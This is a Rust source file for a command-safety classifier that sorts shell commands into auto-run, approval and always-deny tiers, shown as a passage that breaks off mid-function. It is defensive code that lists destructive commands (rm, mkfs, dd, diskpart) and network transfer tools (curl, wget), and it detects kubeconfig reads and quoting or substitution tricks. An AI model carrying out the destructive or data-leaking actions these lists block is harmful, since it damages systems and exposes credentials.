// Command Safety Classifier
//
// Classifies shell commands into three safety tiers:
//   Tier 1 — Auto-execute (read-only, no side effects)
//   Tier 2 — User approval required (potentially mutating)
//   Tier 3 — Always deny (destructive / irreversible)
//
// The pub const arrays below are the single source of truth for both the
// classification logic AND the UI tier-rule listing endpoint.

use serde::{Deserialize, Serialize};

// ── Tier 3: Always deny ───────────────────────────────────────────────────────
// Single-token entries only; multi-word strings cannot match (parse_single_component
// extracts only the first whitespace-delimited token as `command`).

pub const TIER3_COMMANDS: &[&str] = &[
    // Linux — filesystem destruction
    "rm",
    "mkfs",
    "mkfs.ext4",
    "mkfs.xfs",
    "mkfs.btrfs",
    "dd",
    "fdisk",
    "parted",
    "cfdisk",
    "sfdisk",
    "gdisk",
    "wipefs",
    "blkdiscard",
    "mkswap",
    // Linux — volume/storage destruction
    "zpool",
    "dmsetup",
    "cryptsetup",
    "vgremove",
    "lvremove",
    "pvremove",
    "mdadm",
    // Linux — process / system control (all destructive without subcommand context)
    "shutdown",
    "reboot",
    "halt",
    "poweroff",
    "kill",
    "pkill",
    "killall",
    "init",
    // Windows — filesystem / disk destruction
    "format",
    "diskpart",
    "del",
    "erase",
    "sdelete",
    "cipher",
    "bcdedit",
    "bootrec",
    "dism",
    "wimlib-imaging",
    // Windows — destructive item removal
    "remove-item",
    "clear-item",
    // Windows PowerShell — system/process control
    "stop-computer",
    "restart-computer",
    "stop-process",
    "stop-service",
    "start-process",
    "start-service",
    "start-computer",
    "suspend-process",
    "suspend-service",
    "resume-process",
    "resume-service",
    "wait-process",
    "wait-service",
    "wait-computer",
    "invoke-item",
    "clear-recyclebin",
    "clear-host",
    // Windows PowerShell — object/task destruction
    "unregister-scheduledtask",
    "remove-scheduledtask",
    "remove-job",
    "remove-runspace",
    "remove-appdomain",
    "remove-pssession",
    "remove-module",
    "uninstall-package",
    "uninstall-module",
    "remove-wmiobject",
    "remove-itemproperty",
];

// ── Tier 1: kubectl read-only subcommands ─────────────────────────────────────

pub const TIER1_KUBECTL_SUBCOMMANDS: &[&str] = &[
    "get",
    "describe",
    "logs",
    "explain",
    "api-resources",
    "api-versions",
    "cluster-info",
    "top",
    "version",
];

// ── Tier 2: kubectl mutating subcommands ──────────────────────────────────────

pub const TIER2_KUBECTL_SUBCOMMANDS: &[&str] = &[
    "apply",
    "delete",
    "edit",
    "scale",
    "rollout",
    "drain",
    "cordon",
    "uncordon",
    "exec",
    "cp",
    "port-forward",
    "patch",
    "create",
    "replace",
    "label",
    "annotate",
    "taint",
    "set",
];

// ── Tier 1: systemctl read-only subcommands ───────────────────────────────────
// (Previously dead code — systemctl was not in tier1_general so the special
//  case check inside that block never executed.)

pub const TIER1_SYSTEMCTL_SUBCOMMANDS: &[&str] = &[
    "status",
    "is-active",
    "is-enabled",
    "list-units",
    "list-unit-files",
];

// ── Tier 2: systemctl mutating subcommands ────────────────────────────────────

pub const TIER2_SYSTEMCTL_SUBCOMMANDS: &[&str] = &[
    "restart",
    "stop",
    "start",
    "enable",
    "disable",
    "reload",
    "daemon-reload",
    "mask",
    "unmask",
    "preset",
];

// ── Tier 1: Proxmox read-only subcommands ─────────────────────────────────────

pub const TIER1_PROXMOX_SUBCOMMANDS: &[&str] = &["status", "get"];

// ── Tier 2: Proxmox mutating subcommands ──────────────────────────────────────

pub const TIER2_PROXMOX_SUBCOMMANDS: &[&str] =
    &["migrate", "create", "set", "delete", "start", "stop"];

// ── Tier 1: General read-only commands ───────────────────────────────────────

pub const TIER1_GENERAL_COMMANDS: &[&str] = &[
    // Linux — file / process inspection
    "cat",
    "grep",
    "ls",
    "find",
    "df",
    "free",
    "ps",
    "ss",
    "netstat",
    "journalctl",
    "echo",
    "pwd",
    "whoami",
    "date",
    "uptime",
    "head",
    "tail",
    "less",
    "more",
    "wc",
    "sort",
    "uniq",
    "cut",
    "tr",
    "test",
    "stat",
    "file",
    "readlink",
    "which",
    "whereis",
    "type",
    "help",
    "man",
    "info",
    // Linux — hardware / storage inspection (read-only)
    "dmidecode",
    "lscpu",
    "lsblk",
    "lshw",
    "lspci",
    "lsusb",
    "hwinfo",
    "smartctl",
    "vgdisplay",
    "lvdisplay",
    "pvdisplay",
    // Linux — network inspection (read-only)
    "dig",
    "host",
    "nslookup",
    "ldapsearch",
    // Windows cmd — read-only
    "dir",
    "findstr",
    "fc",
    "comp",
    "driverquery",
    "systeminfo",
    "ver",
    "ipconfig",
    "ping",
    "tracert",
    "nbtstat",
    "pathping",
    "hostname",
    "quser",
    "qwinsta",
    "wevtutil",
    "chcp",
    // Windows PowerShell — get-* (read-only by convention)
    "get-process",
    "get-service",
    "get-eventlog",
    "get-childitem",
    "get-content",
    "get-date",
    "get-location",
    "get-physicalmemory",
    "get-processor",
    "get-volume",
    "get-partition",
    "get-disk",
    "get-computerinfo",
    "get-windowsfeature",
    "get-module",
    "get-command",
    "get-wmiobject",
    "get-ciminstance",
    "get-counter",
    "get-netadapter",
    "get-netipaddress",
    "get-netroute",
    "get-nettcpconnection",
    "get-netfirewallrule",
    "get-itemproperty",
    "get-alias",
    "get-variable",
    "get-psdrive",
    "get-clipboard",
    "get-scheduledtask",
    "get-job",
    "get-runspace",
];

// ── Tier 2: General mutating / connecting commands ────────────────────────────

pub const TIER2_GENERAL_COMMANDS: &[&str] = &[
    // Linux — file / permission mutation
    "ssh",
    "scp",
    "rsync",
    "chmod",
    "chown",
    "mv",
    "cp",
    "awk",
    "sed",
    "sudo",
    "ln",
    "touch",
    "truncate",
    "mktemp",
    "mkdir",
    "rmdir",
    "mount",
    "umount",
    // Linux — network with side effects
    "curl",
    "wget",
    "ftp",
    "sftp",
    "tftp",
    // LDAP — mutating directory operations (Bug 3 fix: removed from Tier 1)
    "ldapmodify",
    "ldapdelete",
    "ldapadd",
    "ldapbind",
    "ldifde",
    "csvde",
    // Windows cmd — mutating file / system operations
    "move",
    "ren",
    "rename",
    "copy",
    "xcopy",
    "robocopy",
    "mklink",
    "attrib",
    "cacls",
    "icacls",
    "takeown",
    "setx",
    "reg",
    "schtasks",
    "pushd",
    "popd",
    "subst",
    // Windows PowerShell — set-* / new-* (mutating)
    "set-item",
    "set-itemproperty",
    "set-location",
    "set-variable",
    "set-alias",
    "set-executionpolicy",
    "set-service",
    "set-date",
    "new-item",
    "new-itemproperty",
    "register-scheduledtask",
    "enable-scheduledtask",
    "disable-scheduledtask",
    "new-scheduledtask",
    "new-module",
    "import-module",
    "import-pssession",
    "new-pssession",
    "enter-pssession",
    "new-job",
    "wait-job",
    "receive-job",
];

// ── Argument hardening ───────────────────────────────────────────────────────
// A Tier 1 command keeps auto-execution only while its arguments cannot write,
// execute, or redirect it elsewhere. These checks only ever raise a tier.

/// kubectl flags that take no value and cannot change where kubectl connects,
/// which credentials it sends, or which files it touches.
const KUBECTL_SAFE_BOOL_FLAGS: &[&str] = &[
    "--all-namespaces",
    "--all-containers",
    "--client",
    "--containers",
    "--ignore-errors",
    "--ignore-not-found",
    "--namespaced",
    "--no-headers",
    "--output-watch-events",
    "--prefix",
    "--previous",
    "--recursive",
    "--short",
    "--show-events",
    "--show-kind",
    "--show-labels",
    "--show-managed-fields",
    "--sum",
    "--timestamps",
    "--watch",
    "--watch-only",
];

/// kubectl flags that take a value and are equally harmless.
/// Selector flags whose value may be quoted, in `--flag value` and `--flag=value` form.
const KUBECTL_SELECTOR_FLAGS: &[&str] = &["--field-selector", "--selector", "-l"];
const KUBECTL_SELECTOR_HEADS: &[&str] = &["--field-selector=", "--selector=", "-l=", "-l"];

const KUBECTL_SAFE_VALUE_FLAGS: &[&str] = &[
    "--api-group",
    "--api-version",
    "--chunk-size",
    "--container",
    // Picks a context inside the kubeconfig already chosen; cannot name a server or credentials.
    "--context",
    "--field-selector",
    "--label-columns",
    "--limit-bytes",
    "--max-log-requests",
    "--namespace",
    "--output",
    "--pod-running-timeout",
    "--request-timeout",
    "--selector",
    "--since",
    "--since-time",
    "--sort-by",
    "--tail",
    "--verbs",
];

/// `-o` formats that never read a local file (excludes every `*-file` variant).
const KUBECTL_SAFE_OUTPUTS: &[&str] = &["json", "yaml", "name", "wide", "short", "normal"];
const KUBECTL_SAFE_OUTPUT_PREFIXES: &[&str] = &[
    "jsonpath=",
    "jsonpath-as-json=",
    "custom-columns=",
    "go-template=",
];

/// Tier 1 commands with at least one argument that writes, executes or mutates.
const ARGUMENT_SENSITIVE_COMMANDS: &[&str] = &[
    "date",
    "dig",
    "dmidecode",
    "file",
    "find",
    "hostname",
    "hwinfo",
    "info",
    "ipconfig",
    "journalctl",
    "ldapsearch",
    "less",
    "lshw",
    "man",
    "more",
    "nbtstat",
    "smartctl",
    "sort",
    "ss",
    "systemctl",
    "uniq",
    "wevtutil",
];

/// True if the shell could rewrite this token into something else.
fn is_expandable(token: &str) -> bool {
    token.contains('$')
        // cmd.exe expands `%VAR%` and drops `^`.
        || (cfg!(windows) && token.contains(['%', '^']))
        || (token.contains('{') && (token.contains(',') || token.contains("..")))
        // A leading glob (or `-…`) can match a file name that looks like a flag.
        || (token.starts_with(['-', '*', '?', '[']) && token.contains(['*', '?', '[']))
}

/// One command of a list or pipeline, as a POSIX shell would delimit it.
#[derive(Debug, Default)]
pub(crate) struct Segment {
    pub raw: String,
    /// Words with quotes and escapes removed.
    pub words: Vec<String>,
    /// Has an unquoted glob or a variable expansion.
    pub expands: bool,
}

#[derive(Debug, Default)]
pub(crate) struct Tokens {
    pub segments: Vec<Segment>,
    /// Has an unquoted `;`, `|`, `&` or newline.
    pub has_separator: bool,
    pub has_redirect: bool,
    pub has_substitution: bool,
    pub has_comment: bool,
    pub has_subshell: bool,
    /// `$'…'`, `$"…"` or `${…}`, whose quoting differs between shells.
    pub has_ambiguous_quoting: bool,
    /// A quote or escape is never closed.
    pub unbalanced: bool,
}

#[derive(Default)]
struct Lexer {
    tokens: Tokens,
    segment: Segment,
    word: String,
    in_word: bool,
}

impl Lexer {
    fn push(&mut self, ch: char) {
        self.word.push(ch);
        self.in_word = true;
    }

    fn end_word(&mut self) {
        if std::mem::take(&mut self.in_word) {
            self.segment.words.push(std::mem::take(&mut self.word));
        }
    }

    fn end_segment(&mut self) {
        self.end_word();
        let segment = std::mem::take(&mut self.segment);
        if !segment.raw.trim().is_empty() {
            self.tokens.segments.push(segment);
        }
    }

    fn dollar(&mut self, next: Option<char>, quoted: bool) {
        match next {
            Some('(') => self.tokens.has_substitution = true,
            Some('{') => self.tokens.has_ambiguous_quoting = true,
            Some('\'' | '"') if !quoted => self.tokens.has_ambiguous_quoting = true,
            Some(c) if c.is_alphanumeric() || "_@*#?!$-".contains(c) => self.segment.expands = true,
            _ => {}
        }
    }
}

/// The one quote- and escape-aware tokenizer, shared by classification and
/// execution so the two cannot disagree about where a command ends.
/// Lower-cases a command word and drops a Windows executable extension.
fn fold_command_word(word: &str) -> String {
    // `/bin/rm` and `\rm` run the same program as `rm`.
    let base = word.rsplit(['/', '\\']).next().unwrap_or(word);
    let lower = base.to_lowercase();
    for ext in [".exe", ".com", ".bat", ".cmd"] {
        if let Some(stem) = lower.strip_suffix(ext) {
            return stem.to_string();
        }
    }
    lower
}

pub(crate) fn tokenize(command: &str) -> Tokens {
    let mut lexer = Lexer::default();
    let mut quote = None;
    let mut chars = command.chars().peekable();

    while let Some(ch) = chars.next() {
        if quote.is_none() && matches!(ch, ';' | '|' | '&' | '\n') {
            if matches!(ch, '|' | '&') {
                chars.next_if_eq(&ch);
            }
            lexer.tokens.has_separator = true;
            lexer.end_segment();
            continue;
        }
        lexer.segment.raw.push(ch);
        match (quote, ch) {
            (Some(q), c) if c == q => quote = None,
            (Some('\''), c) => lexer.push(c),
            (_, '\\') => match chars.next() {
                Some(next) => {
                    lexer.segment.raw.push(next);
                    // In double quotes a backslash only escapes these.
                    if quote.is_some() && !matches!(next, '$' | '`' | '"' | '\\' | '\n') {
                        lexer.push('\\');
                    }
                    if next != '\n' {
                        lexer.push(next);
                    }
                }
                None => lexer.tokens.unbalanced = true,
            },
            (_, '$') => {
                lexer.dollar(chars.peek().copied(), quote.is_some());
                lexer.push(ch);
            }
            (_, '`') => {
                lexer.tokens.has_substitution = true;
                lexer.push(ch);
            }
            (Some(_), c) => lexer.push(c),
            (None, '"' | '\'') => {
                quote = Some(ch);
                lexer.in_word = true;
            }
            (None, ' ' | '\t') => lexer.end_word(),
            (None, c) => {
                match c {
                    '#' if !lexer.in_word => lexer.tokens.has_comment = true,
                    '<' | '>' => lexer.tokens.has_redirect = true,
                    '(' | ')' => lexer.tokens.has_subshell = true,
                    '*' | '?' | '[' => lexer.segment.expands = true,
                    _ => {}
                }
                lexer.push(c);
            }
        }
    }

    lexer.tokens.unbalanced |= quote.is_some();
    lexer.end_segment();
    lexer.tokens
}

/// Words of an argument string with shell quoting removed.
fn shell_words(text: &str) -> Vec<String> {
    tokenize(text)
        .segments
        .into_iter()
        .flat_map(|s| s.words)
        .collect()
}

/// True if a command mentions kubectl, however it is quoted or wrapped.
pub(crate) fn mentions_kubectl(command: &str) -> bool {
    command.replace(['"', '\'', '\\'], "").contains("kubectl")
}

/// In a command that is handed a kubeconfig, another part of the pipeline
/// must not be able to read it back.
fn could_read_kubeconfig(segment: &Segment) -> bool {
    // A recursive search can reach the temp file without naming it.
    let recursive_grep = segment.words.first().is_some_and(|w| w == "grep")
        && segment.words.iter().any(|w| {
            has_short_option(w, "rR")
                || is_long_option(w, &["recursive", "dereference-recursive", "directories"])
                || w.ends_with("recurse")
        });
    segment.words.first().is_some_and(|w| w != "kubectl")
        && (segment.expands
            || recursive_grep
            || segment.words.iter().any(|w| {
                let w = w.to_lowercase();
                w.contains("kubeconfig") || w.contains("/proc/")
            }))
}

/// ldapsearch flags that pick the server or read and write local files.
fn has_unsafe_ldapsearch_flag(word: &str) -> bool {
    let Some(cluster) = word.strip_prefix('-') else {
        return false;
    };
    for ch in cluster.chars() {
        if "yHhtT".contains(ch) {
            return true;
        }
        // The rest of the cluster is this flag's value.
        if "bDwslzSEeoOURXYPpfd".contains(ch) {
            break;
        }
    }
    false
}

fn is_safe_kubectl_value(flag: &str, value: &str) -> bool {
    // A value that looks like another flag is not trusted (`--tail -1` is).
    if value.starts_with('-') && value.parse::<i64>().is_err() {
        return false;
    }
    if flag == "--output" || flag == "-o" {
        return KUBECTL_SAFE_OUTPUTS.contains(&value)
            || KUBECTL_SAFE_OUTPUT_PREFIXES
                .iter()
                .any(|p| value.starts_with(p));
    }
    true
}

/// Whole words that only discard or merge standard streams. They cannot create, read
/// or write a file, so they do not change what a command is allowed to do.
const SAFE_REDIRECTS: &[&str] = &["2>/dev/null", "2>&1", ">/dev/null", "1>/dev/null"];

/// `command` without its safe redirects. A redirect counts only as a whole
/// unquoted word (start of text or after whitespace, followed by whitespace or the
/// end), so a word that merely contains one, or a quoted copy, is left alone.
fn strip_safe_redirects(command: &str) -> String {
    let mut out = String::with_capacity(command.len());
    let mut quote: Option<char> = None;
    let mut escaped = false;
    let mut at_word_start = true;
    let mut i = 0;
    while i < command.len() {
        let rest = &command[i..];
        let ch = rest.chars().next().unwrap_or(' ');
        if quote.is_none() && !escaped && at_word_start {
            if let Some(tok) = SAFE_REDIRECTS.iter().find(|t| {
                rest.starts_with(**t)
                    && rest[t.len()..]
                        .chars()
                        .next()
                        .is_none_or(|c| c.is_whitespace())
            }) {
                i += tok.len();
                at_word_start = false;
                continue;
            }
        }
        out.push(ch);
        i += ch.len_utf8();
        let was_escaped = escaped;
        if escaped {
            escaped = false;
        } else if ch == '\\' && quote != Some('\'') {
            escaped = true;
        } else if let Some(q) = quote {
            if ch == q {
                quote = None;
            }
        } else if ch == '"' || ch == '\'' {
            quote = Some(ch);
        }
        at_word_start = quote.is_none() && !was_escaped && !escaped && ch.is_whitespace();
    }
    out
}

/// The shell splits `-o jsonpath='{range .items[*]}{.a}{end}'` on spaces, and a quoted value
/// would otherwise be refused outright (quotes can hide a flag). A quote is accepted only as
/// the opening of an output-format value (`jsonpath=`, `go-template=`, ...), it must close,
/// and what it encloses may not contain a quote, backslash, `$` or backtick. The value is
/// returned as one argument without the quotes. `None` means a quote was used any other way.
fn merge_quoted_output_templates(args: &[String]) -> Option<Vec<(String, bool)>> {
    let mut out = Vec::new();
    let mut words = args.iter();
    while let Some(word) = words.next() {
        if !word.contains(['"', '\'', '\\']) {
            out.push((word.clone(), false));
            continue;
        }
        let at = word.find(['"', '\''])?;
        let (head, rest) = word.split_at(at);
        // A selector value may be quoted so it can hold spaces, `!`, `=` and commas;
        // the same quote rules as output templates apply (closed, no quote, backslash,
        // `$` or backtick inside).
        let selector_head = KUBECTL_SELECTOR_HEADS.contains(&head)
            || (head.is_empty()
                && out.last().is_some_and(|(w, _): &(String, bool)| {
                    KUBECTL_SELECTOR_FLAGS.contains(&w.as_str())
                }));
        let value_head = head
            .strip_prefix("--output=")
            .or_else(|| head.strip_prefix("-o="))
            .or_else(|| head.strip_prefix("-o"))
            .unwrap_or(head);
        if !selector_head && !KUBECTL_SAFE_OUTPUT_PREFIXES.contains(&value_head) {
            return None;
        }
        let quote = rest.chars().next()?;
        let mut inner = rest[1..].to_string();
        while !inner.ends_with(quote) {
            inner.push(' ');
            inner.push_str(words.next()?);
        }
        inner.pop();
        // Inside single quotes the shell passes every character through literally, so
        // `"`, `\` and `$` cannot do anything there (jsonpath templates such as `{"\n"}`
        // or `[?(@.name=="x")]` need them). Not on Windows, where `cmd` does not treat `'`
        // as a quote. In any other quoting those characters stay forbidden. Note that
        // `classify` still escalates any command containing a backtick or `$(`.
        let literal = quote == '\'' && !cfg!(windows);
        if inner.contains('\'') || (!literal && inner.contains(['"', '\\', '`', '$'])) {
            return None;
        }
        out.push((format!("{head}{inner}"), literal));
    }
    Some(out)
}

/// Allowlist check for the arguments of a read-only kubectl subcommand.
fn kubectl_args_are_safe(subcommand: &str, args: &[String]) -> bool {
    let Some(merged) = merge_quoted_output_templates(args) else {
        return false;
    };
    // A template that came from single quotes was vetted by the merge and is literal text.
    if merged
        .iter()
        .any(|(a, literal)| !literal && (a.contains(['"', '\'', '\\']) || is_expandable(a)))
    {
        return false;
    }
    let args: Vec<String> = merged.into_iter().map(|(a, _)| a).collect();
    // `-f` and `-p` mean follow/previous for logs, but filename elsewhere.
    let is_logs = subcommand == "logs";
    let mut args = args.iter();
    while let Some(arg) = args.next() {
        if arg.starts_with("--") {
            let (flag, value) = match arg.split_once('=') {
                Some((f, v)) => (f, Some(v)),
                None => (arg.as_str(), None),
            };
            if KUBECTL_SAFE_BOOL_FLAGS.contains(&flag) || (is_logs && flag == "--follow") {
                continue;
            }
            if !KUBECTL_SAFE_VALUE_FLAGS.contains(&flag) {
                return false;
            }
            let value = value.or_else(|| args.next().map(String::as_str));
            if value.is_some_and(|v| !is_safe_kubectl_value(flag, v)) {
                return false;
            }
        } else if let Some(cluster) = arg.strip_prefix('-') {
            for (i, ch) in cluster.char_indices() {
                match ch {
                    'A' | 'w' => {}
                    'f' | 'p' if is_logs => {}
                    'n' | 'o' | 'l' | 'c' | 'L' => {
                        let rest = &cluster[i + 1..];
                        let value = if rest.is_empty() {
                            args.next().map(String::as_str)
                        } else {
                            Some(rest.strip_prefix('=').unwrap_or(rest))
                        };
                        let flag = format!("-{ch}");
                        if value.is_some_and(|v| !is_safe_kubectl_value(&flag, v)) {
                            return false;
                        }
                        break;
                    }
                    _ => return false,
                }
            }
        }
    }
    true
}

/// True if `word` is one of the long options, including a getopt abbreviation.
fn is_long_option(word: &str, names: &[&str]) -> bool {
    word.strip_prefix("--").is_some_and(|rest| {
        let name = rest.split('=').next().unwrap_or(rest);
        !name.is_empty() && names.iter().any(|n| n.starts_with(name))
    })
}

/// True if `word` is a short-option cluster containing any of `flags`.
fn has_short_option(word: &str, flags: &str) -> bool {
    word.len() > 1
        && word.starts_with('-')
        && !word.starts_with("--")
        && word[1..].chars().any(|c| flags.contains(c))
}

/// Positional arguments, skipping the values of the listed flags.
fn positionals<'a>(words: &'a [String], value_flags: &[&str]) -> Vec<&'a str> {
    let mut out = Vec::new();
    let mut words = words.iter();
    while let Some(word) = words.next() {
        if value_flags.contains(&word.as_str()) {
            words.next();
        } else if !word.starts_with('-') {
            out.push(word.as_str());
        }
    }
    out
}

fn has_side_effect_arguments(command: &str, words: &[String]) -> bool {
    let any = |pred: &dyn Fn(&str) -> bool| words.iter().any(|w| pred(w));
    let option = |short: &str, long: &[&str]| {
        any(&|w| has_short_option(w, short) || is_long_option(w, long))
    };
    match command {
        "find" => any(&|w| {
            ["-exec", "-ok", "-delete", "-fprint", "-fls"]
                .iter()
                .any(|p| w.starts_with(p))
        }),
        "sort" => option("o", &["output", "compress-program"]),
        "uniq" => {
            // A second positional is an output file.
            positionals(words, &["-f", "-s", "-w"]).len() > 1
                || any(&|w| w.contains(['*', '?', '[']))
        }
        "date" => {
            any(&|w| {
                is_long_option(w, &["set"]) || (!w.starts_with("-I") && has_short_option(w, "s"))
            }) || positionals(words, &["-d", "-r", "-f", "-v", "--date", "--reference"])
                .iter()
                .any(|p| !p.starts_with('+'))
        }
        "hostname" => option("Fb", &["file", "boot"]) || !positionals(words, &[]).is_empty(),
        "ipconfig" => match words.first().map(String::as_str) {
            Some("getifaddr" | "getpacket" | "getoption" | "getsummary" | "getiflist") => false,
            _ => any(&|w| !["/all", "/displaydns", "/?"].contains(&w.to_lowercase().as_str())),
        },
        "wevtutil" => words.first().is_some_and(|verb| {
            ![
                "el",
                "enum-logs",
                "gl",
                "get-log",
                "gli",
                "get-log-info",
                "qe",
                "query-events",
                "ep",
                "enum-publishers",
                "gp",
                "get-publisher",
                "/?",
            ]
            .contains(&verb.to_lowercase().as_str())
        }),
        "journalctl" => option(
            "",
            &[
                "vacuum-size",
                "vacuum-time",
                "vacuum-files",
                "rotate",
                "flush",
                "sync",
                "relinquish-var",
                "smart-relinquish-var",
                "setup-keys",
                "update-catalog",
                "cursor-file",
            ],
        ),
        "ss" => option("KD", &["kill", "diag"]),
        "man" => option(
            "PHCMl",
            &["pager", "html", "config-file", "manpath", "local-file"],
        ),
        "info" => option("o", &["output", "dribble", "restore"]),
        // A lesskey file can set LESSOPEN, which is run, and option names are
        // matched loosely by `less`. Paging needs no options, so any is flagged.
        // `more` may be `less`.
        "less" | "more" => any(&|w| w.starts_with('-') || w.starts_with('+')),
        "file" => option("C", &["compile"]),
        "dmidecode" => option("", &["dump-bin"]),
        "smartctl" => option(
            "sStXo",
            &["smart", "saveauto", "test", "abort", "offlineauto", "set"],
        ),
        "lshw" => any(&|w| w.trim_start_matches('-') == "dump"),
        "hwinfo" => option("", &["log", "dump-db", "save-config", "store"]),
        "ldapsearch" => any(&has_unsafe_ldapsearch_flag),
        // `@server` picks who is queried; `-f` / `-k` read local files.
        "dig" => any(&|w| w.starts_with('@') || has_short_option(w, "fk")),
        "nbtstat" => any(&|w| w == "-R" || w == "-RR"),
        // `-H` / `-M` connect to another host or container.
        "systemctl" => option("HM", &["host", "machine"]),
        _ => false,
    }
}

/// Why an otherwise read-only component must be approved, if it must.
fn unsafe_argument_reason(component: &CommandComponent) -> Option<String> {
    let command = component.command.as_str();
    let args: Vec<String> = component
        .subcommand
        .iter()
        .chain(&component.args)
        .cloned()
        .collect();

    if command == "kubectl" {
        let (subcommand, rest) = args.split_first()?;
        return (TIER1_KUBECTL_SUBCOMMANDS.contains(&subcommand.as_str())
            && !kubectl_args_are_safe(subcommand, rest))
        .then(|| "kubectl arguments are not on the read-only allowlist".to_string());
    }

    if !ARGUMENT_SENSITIVE_COMMANDS.contains(&command) {
        return None;
    }
    (args.iter().any(|a| is_expandable(a))
        || has_side_effect_arguments(command, &shell_words(&args.join(" "))))
    .then(|| format!("'{command}' has arguments that may write, execute or mutate"))
}

// ─────────────────────────────────────────────────────────────────────────────

#[derive(Debug, PartialEq, Clone)]
pub enum CommandTier {
    Tier1, // Auto-execute
    Tier2, // Requires approval
    Tier3, // Always deny
}

impl CommandTier {
    pub fn to_tier_number(&self) -> i32 {
        match self {
            CommandTier::Tier1 => 1,
            CommandTier::Tier2 => 2,
            CommandTier::Tier3 => 3,
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
pub struct CommandComponent {
    pub command: String,
    pub subcommand: Option<String>,
    pub args: Vec<String>,
}

#[derive(Debug)]
pub struct ClassificationResult {
    pub tier: CommandTier,
    pub components: Vec<CommandComponent>,
    /// The components whose own command is a Tier 2 operation (the reason a command
    /// needs approval when no risk factor applies). Used to match approved-command rules.
    pub escalating: Vec<CommandComponent>,
    pub reasoning: String,
    pub risk_factors: Vec<String>,
}

/// Structured tier rules returned by `get_rules()` for UI consumption.
/// Each field is a Vec of the actual command/subcommand strings the classifier
/// uses, so additions to the const arrays automatically appear in the UI.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ClassifierRules {
    pub tier1_kubectl: Vec<String>,
    pub tier1_systemctl: Vec<String>,
    pub tier1_proxmox: Vec<String>,
    pub tier1_general: Vec<String>,
    pub tier2_kubectl: Vec<String>,
    pub tier2_systemctl: Vec<String>,
    pub tier2_proxmox: Vec<String>,
    pub tier2_general: Vec<String>,
    pub tier3: Vec<String>,
}

pub struct CommandClassifier;

impl Default for CommandClassifier {
    fn default() -> Self {
        Self::new()
    }
}

impl CommandClassifier {
    pub fn new() -> Self {
        CommandClassifier
    }

    /// Return the live tier rule data for UI rendering.
    /// Derives directly from the module-level const arrays — stays in sync
    /// automatically whenever the arrays are updated.
    pub fn get_rules() -> ClassifierRules {
        ClassifierRules {
            tier1_kubectl: TIER1_KUBECTL_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier1_systemctl: TIER1_SYSTEMCTL_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier1_proxmox: TIER1_PROXMOX_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier1_general: TIER1_GENERAL_COMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier2_kubectl: TIER2_KUBECTL_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier2_systemctl: TIER2_SYSTEMCTL_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier2_proxmox: TIER2_PROXMOX_SUBCOMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier2_general: TIER2_GENERAL_COMMANDS
                .iter()
                .map(|s| s.to_string())
                .collect(),
            tier3: TIER3_COMMANDS.iter().map(|s| s.to_string()).collect(),
        }
    }

    pub fn classify(&self, command: &str) -> ClassificationResult {
        // Safe stream redirects (`2>/dev/null`, `2>&1`) are not analysed as redirects.
        // Not on Windows: `cmd` has no `/dev/null` and would open a real file.
        let stripped = if cfg!(windows) {
            command.to_string()
        } else {
            strip_safe_redirects(command)
        };
        let command = stripped.as_str();
        let mut risk_factors = Vec::new();

        // Check for command substitution
        if command.contains("$(") || command.contains('`') {
            risk_factors.push("command_substitution".to_string());
        }

        // Redirections write or read arbitrary files.
        if command.contains(['<', '>']) {
            risk_factors.push("shell_redirection".to_string());
        }

        // A backslash-newline joins two lines that are classified separately.
        if command.contains("\\\n") || command.contains("\\\r\n") {
            risk_factors.push("line_continuation".to_string());
        }

        let tokens = tokenize(command);
        for (found, risk) in [
            (tokens.unbalanced, "unbalanced_quotes"),
            (tokens.has_comment, "shell_comment"),
            (tokens.has_subshell, "subshell"),
            (tokens.has_ambiguous_quoting, "ambiguous_quoting"),
        ] {
            if found {
                risk_factors.push(risk.to_string());
            }
        }

        // Shells disagree with us about what else separates words.
        if command
            .chars()
            .any(|c| (c.is_whitespace() || c.is_control()) && !matches!(c, ' ' | '\t' | '\n'))
        {
            risk_factors.push("control_characters".to_string());
        }

        if mentions_kubectl(command) && tokens.segments.iter().any(could_read_kubeconfig) {
            risk_factors.push("kubeconfig_access".to_string());
        }

        // Parse into components twice: as the shell delimits them, and also
        // ignoring quotes, so that text such as `bash -c "x; rm"` keeps the
        // higher tier. The result is the most restrictive of both.
        let mut components: Vec<CommandComponent> = tokens
            .segments
            .iter()
            .map(|s| Self::parse_single_component(s.raw.trim()))
            .collect();
        let quote_blind: Vec<CommandComponent> = Self::parse_command_structure(command)
            .into_iter()
            .filter(|c| !components.contains(c))
            .collect();
        let quoted_count = components.len();
        components.extend(quote_blind);

        let mut highest_tier = CommandTier::Tier1;
        let mut reasoning_parts = Vec::new();
        let mut escalating: Vec<CommandComponent> = Vec::new();

        for (index, component) in components.iter().enumerate() {
            // The quote-blind pass exists to keep a *known* risky command hidden inside
            // quotes (`bash -c "x; rm"`) at its tier. A fragment of a quoted argument
            // such as `csi-plugin'` from `grep -E 'a|csi-plugin'` is not a command: the
            // wrapper that would run it is classified on its own.
            if index >= quoted_count && !self.is_known_command(&component.command) {
                continue;
            }
            let tier =
                self.classify_single_command(&component.command, component.subcommand.as_deref());

            match tier {
                CommandTier::Tier3 => {
                    highest_tier = CommandTier::Tier3;
                    reasoning_parts.push(format!(
                        "'{}' is a destructive operation",
                        component.command
                    ));
                }
                CommandTier::Tier2 => {
                    escalating.push(component.clone());
                    if highest_tier != CommandTier::Tier3 {
                        highest_tier = CommandTier::Tier2;
                        reasoning_parts
                            .push(format!("'{}' is a mutating operation", component.command));
                    }
                }
                CommandTier::Tier1 => {
                    if reasoning_parts.is_empty() && highest_tier == CommandTier::Tier1 {
                        reasoning_parts.push("read-only operations only".to_string());
                    }
                }
            }
        }

        let mut escalations: Vec<String> = risk_factors
            .iter()
            .map(|risk| format!("contains {}", risk.replace('_', " ")))
            .collect();
        for reason in components.iter().filter_map(unsafe_argument_reason) {
            risk_factors.push("unsafe_arguments".to_string());
            escalations.push(reason);
        }

        // Any of the above escalates to Tier 2 minimum
